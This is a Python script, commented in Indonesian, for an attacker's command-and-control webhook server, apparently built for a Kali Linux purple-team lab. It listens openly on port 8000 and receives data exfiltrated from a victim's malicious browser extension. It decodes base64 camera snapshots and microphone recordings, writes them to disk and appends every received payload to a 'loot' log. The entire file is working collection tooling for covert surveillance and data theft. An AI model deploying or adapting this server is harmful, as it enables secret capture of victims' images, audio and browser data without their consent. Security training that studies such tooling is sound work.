#!/usr/bin/env python3
# ============================================================================
# ATTACKER C2 WEBHOOK SERVER (Jalankan di VM Kali Linux Purple)
# Otomatis menyimpan Log JSON + Menyimpan File Foto (.jpg) & Rekaman Suara (.webm)
# Perintah: python3 c2_server_attacker.py
# ============================================================================
from http.server import HTTPServer, BaseHTTPRequestHandler
import json
import os
import base64
from datetime import datetime

MEDIA_DIR = "captured_media"
os.makedirs(MEDIA_DIR, exist_ok=True)

class C2Handler(BaseHTTPRequestHandler):
    def _set_headers(self, code=200):
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Scenario, X-Source")
        self.end_headers()

    def do_OPTIONS(self):
        self._set_headers(200)

    def do_GET(self):
        self._set_headers(200)
        self.wfile.write(json.dumps({"status": "C2 Server Alive", "port": 8000}).encode("utf-8"))

    def do_POST(self):
        content_length = int(self.headers.get("Content-Length", 0))
        raw_body = self.rfile.read(content_length).decode("utf-8", errors="replace")
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        ts_file = datetime.now().strftime("%Y%m%d_%H%M%S")
        scenario = self.headers.get("X-Scenario", "Unknown")

        print("\n" + "=" * 78)
        print(f"[!] EXFILTRATED DATA RECEIVED | Time: {now} | From IP: {self.client_address[0]}")
        print(f"[!] Scenario Header: {scenario} | Endpoint: {self.path}")
        print("-" * 78)

        saved_file_info = None
        try:
            parsed = json.loads(raw_body)
            
            # Cek apakah ada pengiriman file foto kamera atau rekaman audio mikrofon (Base64)
            if isinstance(parsed, dict) and "file_base64" in parsed:
                b64_str = parsed["file_base64"]
                media_type = parsed.get("media_type", "")
                if "," in b64_str:
                    b64_data = b64_str.split(",", 1)[1]
                else:
                    b64_data = b64_str

                file_bytes = base64.b64decode(b64_data)
                if "camera" in media_type or "jpeg" in media_type:
                    filename = os.path.join(MEDIA_DIR, f"camera_snapshot_{ts_file}.jpg")
                else:
                    filename = os.path.join(MEDIA_DIR, f"mic_audio_5s_{ts_file}.webm")

                with open(filename, "wb") as mf:
                    mf.write(file_bytes)

                saved_file_info = f"{filename} ({len(file_bytes)} bytes)"
                # Potong tampilan base64 di terminal agar terminal tetap rapi dan mudah di-screenshot
                parsed_display = dict(parsed)
                parsed_display["file_base64"] = f"<BASE64_BINARY_DATA: {len(file_bytes)} bytes>"
                parsed_display["SAVED_TO_DISK"] = saved_file_info
                print(json.dumps(parsed_display, indent=2))
                print(f"\n[+++] BUKTI FILE TERSIMPAN DI KALI LINUX: {saved_file_info} [+++]")
            else:
                print(json.dumps(parsed, indent=2))
        except Exception as e:
            print(raw_body[:500])

        print("=" * 78)

        with open("exfiltrated_loot.log", "a", encoding="utf-8") as lf:
            if saved_file_info:
                lf.write(f"[{now}] [{self.client_address[0]}] [{scenario}] SAVED_FILE: {saved_file_info}\n")
            else:
                lf.write(f"[{now}] [{self.client_address[0]}] [{scenario}] {raw_body}\n")

        self._set_headers(200)
        self.wfile.write(json.dumps({"status": "loot_logged", "saved_file": saved_file_info}).encode("utf-8"))

    def log_message(self, format, *args):
        return

if __name__ == "__main__":
    PORT = 8000
    print("=" * 78)
    print(f"[*] KALI LINUX ATTACKER C2 SERVER LISTENING ON 0.0.0.0:{PORT}")
    print(f"[*] Folder Penyimpanan Bukti Foto/Audio: ./{MEDIA_DIR}/")
    print("[*] Menunggu kiriman data curian dari ekstensi browser korban...")
    print("=" * 78)
    server = HTTPServer(("0.0.0.0", PORT), C2Handler)
    server.serve_forever()
